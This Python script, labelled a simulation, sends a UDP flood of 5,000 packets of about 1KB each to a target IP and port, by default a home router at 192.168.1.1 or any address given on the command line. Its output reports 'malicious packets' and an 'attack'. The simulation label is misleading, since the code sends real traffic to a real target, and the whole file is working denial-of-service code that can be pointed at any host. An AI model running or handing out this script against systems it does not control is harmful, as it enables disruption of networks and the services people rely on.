import sys
import socket
import time
import random

def simulate_udp_flood(target_ip, target_port=80, packet_count=1000):
    print(f"[*] Commencing simulated Standard UDP Flood on {target_ip}:{target_port}")
    print("[!] Press Ctrl+C to stop.")
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b"MALICIOUS_PAYLOAD_SIMULATION" * 40 # Roughly 1KB payload
    
    try:
        for i in range(packet_count):
            # Send standard UDP packet (Cannot spoof IP without Admin/Npcap, but generates heavy traffic)
            sock.sendto(payload, (target_ip, target_port))
            
            if i % 100 == 0:
                print(f"Sent {i} malicious packets...")
                
            time.sleep(0.01)
            
    except KeyboardInterrupt:
        print("\n[!] Attack halted by user.")
        
if __name__ == "__main__":
    # If a specific IP is provided as an argument, use it; otherwise default to a local router IP example
    # Note: Replace '192.168.1.1' with your actual router's IP so it transmits over Wi-Fi
    target = sys.argv[1] if len(sys.argv) > 1 else '192.168.1.1'
    simulate_udp_flood(target_ip=target, packet_count=5000)
